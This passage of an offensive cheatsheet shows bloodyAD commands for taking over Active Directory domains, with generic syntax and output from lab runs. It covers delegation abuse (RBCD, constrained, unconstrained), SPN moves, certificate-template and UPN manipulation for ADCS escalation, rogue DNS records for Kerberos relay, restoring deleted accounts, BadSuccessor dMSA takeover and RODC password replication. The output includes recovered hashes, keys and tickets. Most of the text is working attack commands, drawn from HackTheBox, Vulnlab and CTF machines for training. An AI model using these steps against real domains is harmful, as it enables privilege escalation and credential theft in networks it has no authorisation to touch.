msDS-ManagedPasswordId: AQAAAEtEU0sCAAAAbAEAAAIAAAAAAAAAM1Hudw9yHvOOVt4ob5...[snip]
sAMAccountName: Pong_gMSA$
```

## Delegation

### MachineAccountQuota

How many computer accounts a normal user can create, 10 by default. Above 0 you can [Create a Computer Account](#create-a-computer-account) for RBCD.

```
bloodyAD --host $dc -d $domain -u $username -p $password get object 'DC=domain,DC=local' --attr ms-DS-MachineAccountQuota
```

```
$ bloodyAD -d darkcorp.htb -u administrator -p :fcb3ca5a19a1ccf2d14c13e8b64cde0f --host dc-01.darkcorp.htb get object 'DC=darkcorp,DC=htb' --attr ms-DS-MachineAccountQuota

distinguishedName: DC=darkcorp,DC=htb
ms-DS-MachineAccountQuota: 0
```

Change it as a Domain Admin

```
$ bloodyAD -d darkcorp.htb -u administrator -p :fcb3ca5a19a1ccf2d14c13e8b64cde0f --host dc-01.darkcorp.htb set object 'DC=darkcorp,DC=htb' ms-DS-MachineAccountQuota -v 10
[+] DC=darkcorp,DC=htb's ms-DS-MachineAccountQuota has been updated
```

### Create a Computer Account

A computer account has an SPN, which RBCD and S4U need.

```
bloodyAD --host $dc -d $domain -u $username -p $password add computer $computer_name $computer_password
```

```
$ bloodyAD --host DC1.delegate.vl -d delegate.vl -u n.thompson -p 'KALEB_2341' add computer meow 'P@ssw0rd'
[+] meow created
```

### Resource Based Constrained Delegation

With write access to a computer or service account, let an account you control (with an SPN) impersonate anyone to it. Then request a ticket with `getST.py -impersonate administrator`.

```
bloodyAD --host $dc -d $domain -u $username -p $password add rbcd $target 'YOUR_ACCOUNT$'
```

```
$ bloodyAD --host dc2.domain.local -d domain.local -u 'C.Carlssen' -k add rbcd svc_sql 'meow$'
[!] No security descriptor has been returned, a new one will be created
[+] meow$ can now impersonate users on svc_sql via S4U2Proxy
```

A gMSA works too, it already has an SPN

```
$ bloodyAD --host dc2.pong.htb --dc-ip 192.168.2.2 -d pong.htb -k add rbcd svc_sql 'Pong_gMSA$'
[!] No security descriptor has been returned, a new one will be created
[+] Pong_gMSA$ can now impersonate users on svc_sql via S4U2Proxy
```

Remove it afterwards with `remove rbcd $target 'YOUR_ACCOUNT$'`.

### Constrained Delegation

Needs SeEnableDelegationPrivilege and control of an account. Set the SPN it may delegate to in `msDS-AllowedToDelegateTo`, add `TRUSTED_TO_AUTH_FOR_DELEGATION` so it can impersonate anyone without their ticket, then request a ticket with `getST.py -spn $spn -impersonate $user`.

```
$ bloodyAD --host $dc -d $domain -u $username -p $password set object $target msDS-AllowedToDelegateTo -v "ldap/$dc"
$ bloodyAD --host $dc -d $domain -u $username -p $password add uac $target -f TRUSTED_TO_AUTH_FOR_DELEGATION
```

```
$ bloodyAD --host DC.hsm-defense.local -d hsm-defense.local -k set object 'HELPDESK01$' msDS-AllowedToDelegateTo -v 'ldap/DC.hsm-defense.local'
[+] HELPDESK01$'s msDS-AllowedToDelegateTo has been updated
```

```
$ bloodyAD --host DC.hsm-defense.local -d hsm-defense.local -k add uac 'HELPDESK01$' -f TRUSTED_TO_AUTH_FOR_DELEGATION
[+] ['TRUSTED_TO_AUTH_FOR_DELEGATION'] property flags added to HELPDESK01$'s userAccountControl
```

On Redelegate the flag was added the same way after setting the SPN from PowerShell

```
$ bloodyAD -u helen.frost -p 'P@ssword1' -d redelegate.vl --host dc.redelegate.vl add uac 'FS01$' -f TRUSTED_TO_AUTH_FOR_DELEGATION
[-] ['TRUSTED_TO_AUTH_FOR_DELEGATION'] property flags added to FS01$'s userAccountControl
```

Writeup: [Redelegate](https://seriotonctf.github.io/Redelegate-Vulnlab/)

### Unconstrained Delegation

Needs SeEnableDelegationPrivilege. A computer with `TRUSTED_FOR_DELEGATION` receives the TGT of anyone who authenticates to it. Create a computer, add the flag, give it a DNS record and an SPN, then coerce a DC to it with krbrelayx listening.

```
bloodyAD --host $dc -d $domain -u $username -p $password add uac 'YOUR_COMPUTER$' -f TRUSTED_FOR_DELEGATION
```

```
$ bloodyAD -u n.thompson -p KALEB_2341 --host DC1.delegate.vl add uac 'serio$' -f TRUSTED_FOR_DELEGATION
[-] ['TRUSTED_FOR_DELEGATION'] property flags added to serio$'s userAccountControl
```

```
$ bloodyAD --host dc1.delegate.vl -d delegate.vl -u n.thompson -p KALEB_2341 get object serio$ | grep userAccountControl
userAccountControl: WORKSTATION_TRUST_ACCOUNT; TRUSTED_FOR_DELEGATION
```

Writeup: [Abusing Unconstrained Delegation](https://seriotonctf.github.io/Abusing-Unconstrained-Delegation/)

### Move an SPN

An SPN can only exist once in the domain. To make tickets for an SPN go to another account, remove it from the old one and add it to the new one. `msldap` gives access to the msldap commands through bloodyAD.

```
$ bloodyAD --host $dc -d $domain -u $username -p $password msldap delspn $old_DN $spn
$ bloodyAD --host $dc -d $domain -u $username -p $password msldap addspn $new_DN $spn
```

```
$ bloodyAD --host DC01.pirate.htb -d pirate.htb -u a.white_adm -p 0xdf0xdf. msldap delspn "CN=WEB01,CN=COMPUTERS,DC=PIRATE,DC=HTB" "HTTP/WEB01.pirate.htb"
SPN removed!
```

```
$ bloodyAD --host DC01.pirate.htb -d pirate.htb -u a.white_adm -p 0xdf0xdf. msldap addspn "CN=DC01,OU=DOMAIN CONTROLLERS,DC=PIRATE,DC=HTB" "HTTP/WEB01.pirate.htb"
SPN added!
```

## ADCS Helpers

These changes set up an ADCS attack. The certificate side is in the [Certipy cheatsheet](https://seriotonctf.github.io/ADCS-Attacks-with-Certipy/).

### Change the UPN

ESC9, ESC10 and ESC16: set a victim's UPN to the name of the account you want, request a certificate as the victim, then set the UPN back.

```
bloodyAD --host $dc -d $domain -u $username -p $password set object $victim userPrincipalName -v $new_upn
```

```
$ bloodyAD --host "dc-01.darkcorp.htb" -d "darkcorp.htb" -u john.w -p 'Pack_Beneath_Solid9!' set object angela.w userPrincipalName -v angela.w.adm
[+] angela.w's userPrincipalName has been updated
```

```
$ bloodyAD --host "dc-01.darkcorp.htb" -d "darkcorp.htb" -u john.w -p 'Pack_Beneath_Solid9!' get object angela.w --attr userPrincipalName

distinguishedName: CN=Angela Williams,CN=Users,DC=darkcorp,DC=htb
userPrincipalName: angela.w.adm
```

### Change the Mail

ESC14 B: when a template puts the email in the certificate, set a victim's `mail` to the address in the target's `altSecurityIdentities`, then enroll as the victim.

```
bloodyAD --host $dc -d $domain -u $username -p $password set object $victim mail -v $target_mail
```

```
$ bloodyAD --host dc01.scepter.htb -d scepter.htb -u a.carter -p P@ssw0rd set object d.baker mail -v h.brown@scepter.htb
[+] d.baker's mail has been updated
```

### altSecurityIdentities (ESC14)

`altSecurityIdentities` maps certificates to an account. With write access to it, map an email you control, then authenticate as that account with a certificate holding that email.

```
bloodyAD --host $dc -d $domain -u $username -p $password set object $target altSecurityIdentities -v 'X509:<RFC822>user@domain.local'
```

```
$ bloodyAD --host dc01.scepter.htb -d scepter.htb -s -k -u h.brown set object p.adams altSecurityIdentities -v 'X509:<RFC822>p.adams@scepter.htb'
[+] p.adams's altSecurityIdentities has been updated
```

```
$ bloodyAD --host dc01.scepter.htb -d scepter.htb -s -k -u h.brown get object p.adams | grep altSecurityIdentities
altSecurityIdentities: X509:<RFC822>p.adams@scepter.htb
```

### Edit a Certificate Template

ESC4: with write access to a template, `msPKI-Certificate-Name-Flag` set to `1` lets the enrollee supply the subject, which makes it ESC1. Then grant yourself enrollment.

```
$ bloodyAD -d 'ping.htb' -u 'R.Martinelli@pong.htb' -k --host 'dc1.ping.htb' --dc-ip 10.129.44.172 set object 'CN=SmartcardAuthentication,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb' msPKI-Certificate-Name-Flag -v 1
[+] CN=SmartcardAuthentication,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb's msPKI-Certificate-Name-Flag has been updated
```

```
$ bloodyAD -d 'ping.htb' -u 'R.Martinelli@pong.htb' -k --host 'dc1.ping.htb' --dc-ip 10.129.44.172 msldap addenrollmentright 'SmartcardAuthentication' 'CN=C.Roberts,CN=Users,DC=ping,DC=htb'
SD set sucessfully
```

## DNS

### Add a DNS Record

Authenticated users can add records to the AD integrated zone by default. Point a name at your IP to catch authentications from services that look it up: a missing SQL server, a WSUS server, a host for coercion.

```
bloodyAD --host $dc -d $domain -u $username -p $password add dnsRecord $record_name $attacker_ip
```

```
$ bloodyAD --host S200401.overwatch.htb -u sqlsvc -p TI0LKcfHzZw1Vv add dnsRecord SQL07 10.10.14.61
[+] SQL07 has been successfully added
```

Remove it afterwards with `remove dnsRecord $record_name $attacker_ip`.

### Kerberos Relay Record

For Kerberos relay through coercion, the record is the hostname of the target followed by an empty marshalled `CREDENTIAL_TARGET_INFORMATION`. The client asks for a ticket for the real host, but connects to your IP.

```
bloodyAD --host $dc -d $domain -u $username -p $password add dnsRecord ${dc_name}1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA $attacker_ip
```

```
$ bloodyAD -u Rosie.Powell -p Cicada123 -d cicada.vl -k --host DC-JPQ225.cicada.vl add dnsRecord DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA 10.10.14.79
[+] DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA has been successfully added
```

## Deleted Objects

### Find Deleted Objects

Deleted objects stay in `CN=Deleted Objects` for a while with their groups and attributes. `get writable` lists the ones you can restore. Recent versions include them by default (`--exclude-del` hides them), older ones need `--include-del`.

```
bloodyAD --host $dc -d $domain -u $username -p $password get writable
```

```
$ bloodyAD --host dc.voleur.htb -d voleur.htb -u svc_ldap -p M1XyC9pW7qT5Vn -k get writable --include-del
...[snip]...
distinguishedName: CN=Todd Wolfe\0ADEL:1c6b1deb-c372-4cbb-87b1-15031de169db,CN=Deleted Objects,DC=voleur,DC=htb
permission: CREATE_CHILD; WRITE
...[snip]...
```

To read every deleted object with its attributes, add the LDAP controls for deleted and recycled objects

```
bloodyAD --host $dc -d $domain -u $username -p $password get search -c 1.2.840.113556.1.4.2064 -c 1.2.840.113556.1.4.2065
```

### Restore a Deleted Object

Brings the object back to its old OU with its groups. Then reset its password or use its old credentials.

```
bloodyAD --host $dc -d $domain -u $username -p $password set restore $target
```

```
$ bloodyAD --host dc.voleur.htb -d voleur.htb -u svc_ldap -p M1XyC9pW7qT5Vn -k set restore todd.wolfe
[+] todd.wolfe has been restored successfully under CN=Todd Wolfe,OU=Second-Line Support Technicians,DC=voleur,DC=htb
```

## Domain Escalation

### BadSuccessor (dMSA)

On a Server 2025 DC, a delegated Managed Service Account (dMSA) can take over a "predecessor" account and gets its privileges. With CreateChild on any OU, create a dMSA that supersedes Administrator. `-t` is the account to take over (Administrator by default), `--ou` where to create the dMSA. `--prepatch` is for DCs older than build 26100.4946: it skips writing the `msDS-Superseded*` attributes on the target.

```
bloodyAD --host $dc -d $domain -u $username -p $password add badSuccessor $dmsa_name -t $target_DN --ou $DN
```

```
$ KRB5CCNAME=ryan.brooks.ccache bloodyAD -d checkpoint.htb --host DC01.checkpoint.htb --dc-ip 10.129.109.154 -k add badSuccessor df_dmsa --ou 'OU=DMSAHolder,DC=checkpoint,DC=htb' -t 'CN=SVC_DEPLOY,OU=SERVICEACCOUNTS,DC=CHECKPOINT,DC=HTB'
Clock skew detected. Adjusting local time by 7:00:02.085559. Retrying operation.
[+] Creating DMSA df_dmsa$ in OU=DMSAHolder,DC=checkpoint,DC=htb
[+] Impersonating: CN=SVC_DEPLOY,OU=SERVICEACCOUNTS,DC=CHECKPOINT,DC=HTB
Clock skew detected. Adjusting local time by 7:00:01.648191. Retrying operation.

Realm        : CHECKPOINT.HTB
Sname        : krbtgt/CHECKPOINT.HTB
UserName     : df_dmsa$
UserRealm    : checkpoint.htb
StartTime    : 2026-10-19 00:51:15+00:00
EndTime      : 2026-10-19 10:47:55+00:00
RenewTill    : 2026-10-26 00:47:55+00:00
Flags        : enc-pa-rep, forwarded, pre-authent, forwardable, renewable
Keytype      : 18
Key          : YcKwcO94gOsAh1RiFqyvlJGN/Dqvir4YGf1UYTZm4eg=
EncodedKirbi : 

    doIFzzCCBcugAwIBBaEDAgEWooIEvTCCBLlhggS1MIIEsaADAgEFoRAbDkNIRUNLUE9JTlQuSFRCoiMwIaADAgECoRowGBsGa3Ji
    ...[snip]...
[+] dMSA TGT stored in ccache file df_dmsa_na.ccache

dMSA current keys found in TGS:
AES256: 28de0079b3558e076f17a47613e94d5ca215427f6bb31192670ce7ca44eae513
AES128: b1ae149b19996e0fa6745971812d9a08
RC4: 97c13d761a155547def03f846df80ada

dMSA previous keys found in TGS (including keys of preceding managed accounts):
RC4: e16081eb077aca74bdbf8af12af43ac9
```

The dMSA TGT is saved to a ccache and already carries the target's privileges. The previous keys are the target's own keys, so the RC4 under "previous keys" is the NT hash of the account you took over.

### RODC Password Replication

A Read Only DC only caches the passwords of the accounts allowed in `msDS-RevealOnDemandGroup` and not in `msDS-NeverRevealGroup`. With write access to the RODC object, allow Administrator and clear the deny list, then forge a ticket with the RODC krbtgt key.

```
$ bloodyad --host dc01.garfield.htb -d garfield.htb -u 'l.wilson_adm' -p 'P@ssw0rd' set object 'RODC01$' 'msDS-RevealOnDemandGroup' -v 'CN=Administrator,CN=Users,DC=garfield,DC=htb'
$ bloodyad --host dc01.garfield.htb -d garfield.htb -u 'l.wilson_adm' -p 'P@ssw0rd' set object 'RODC01$' 'msDS-NeverRevealGroup'
```

## Gotchas

### Refresh Your Ticket

Group membership is stored in the TGT. After you add yourself to a group, a ticket requested before the change still fails with `insufficientAccessRights`. Request a new one with `getTGT.py`, or pass `-u` and `-p` with `-k` so bloodyAD gets a fresh ticket on every run.

```
$ KRB5CCNAME=gmsa01\$.ccache bloodyAD -d vintage.htb -k --host "dc01.vintage.htb" remove uac svc_sql -f ACCOUNTDISABLE
...[snip]...
msldap.commons.exceptions.LDAPModifyException: LDAP Modify operation failed on DN CN=svc_sql,OU=Pre-Migration,DC=vintage,DC=htb! Result code: "insufficientAccessRights" Reason: "b'00002098: SecErr: DSID-031514B3, problem
```

```
$ bloodyAD -d vintage.htb -k --host dc01.vintage.htb -u 'GMSA01$' -p b3a15bbdfb1c53238d4b50ea2c4d1178 -f rc4 remove uac svc_sql -f ACCOUNTDISABLE
[-] ['ACCOUNTDISABLE'] property flags removed from svc_sql's userAccountControl
```

### Hashes With Kerberos

With NTLM, give the hash as `-p :$hash`. With `-k`, give only the NT hash and add `-f rc4`.

```
$ bloodyAD -d vintage.htb -k --host dc01.vintage.htb -u 'GMSA01$' -p b3a15bbdfb1c53238d4b50ea2c4d1178 -f rc4 add groupMember ServiceManagers 'GMSA01$'
[+] GMSA01$ added to ServiceManagers
```

### adminCount and Inheritance

Members of privileged groups have `adminCount: 1`. SDProp resets their DACL every hour and they do not inherit ACEs from their OU, so GenericAll on the OU does not reach them. Check with [LDAP Search](#ldap-search) and pick a target without it.

### Protected Accounts

A password reset can work and the logon still fail with `KDC_ERR_CLIENT_REVOKED`, when the account is in a group that blocks it (Protected Users or a custom policy). Look for a group you can [remove](#remove-a-member) it from.

```
$ bloodyAD -d rustykey.htb --host dc.rustykey.htb -u 'IT-COMPUTER3$' -p 'Rusty88!' -k set password gg.anderson '0xdf0xdf.'
[+] Password changed successfully!
$ getTGT.py 'rustykey.htb/gg.anderson:0xdf0xdf.'
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies 

Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
```

### Minimum Password Age

If the password was changed recently, the domain policy blocks another change. Use [Shadow Credentials](#shadow-credentials) instead.

```
$ KRB5CCNAME=Haze-IT-Backup\$.ccache bloodyAD --host dc01.haze.htb -d haze.htb -u 'Haze-IT-Backup$' -k set password edward.martin '0xdf0xdf!!!'
Traceback (most recent call last):
...[snip]...
msldap.commons.exceptions.LDAPModifyException: 
Password can't be changed before -2 days, 2:59:25.821606 because of the minimum password age policy.
```

## Resources

- https://github.com/CravateRouge/bloodyAD/wiki/User-Guide
- https://github.com/CravateRouge/bloodyAD/wiki/Access-Control
- https://www.thehacker.recipes/ad/movement/dacl/
- https://www.thehacker.recipes/ad/movement/kerberos/delegations/
- https://github.com/ShutdownRepo/targetedKerberoast
- https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory
- https://0xdf.gitlab.io/

## Practice

Machines used for the examples in this cheatsheet:

- **HackTheBox:** Checkpoint, DarkCorp, EscapeTwo, Garfield, Haze, Logging, Mirage, Overwatch, PingPong, Pirate, Puppy, Rebound, RustyKey, Scepter, TombWatcher, Vintage, Voleur
- **Vulnlab:** [Delegate](https://seriotonctf.github.io/Abusing-Unconstrained-Delegation/), [Redelegate](https://seriotonctf.github.io/Redelegate-Vulnlab/), [Retro2](https://seriotonctf.github.io/Retro2-Vulnlab/), VulnCicada
- **Kenolab:** [GameMaster](https://seriotonctf.github.io/GameMaster-Kenolab/)
- **CTF:** [AKTIVKATALOG](https://seriotonctf.github.io/AKTIVKATALOG-2-Hack-lu-CTF-2025/) (Hack.lu CTF 2025)
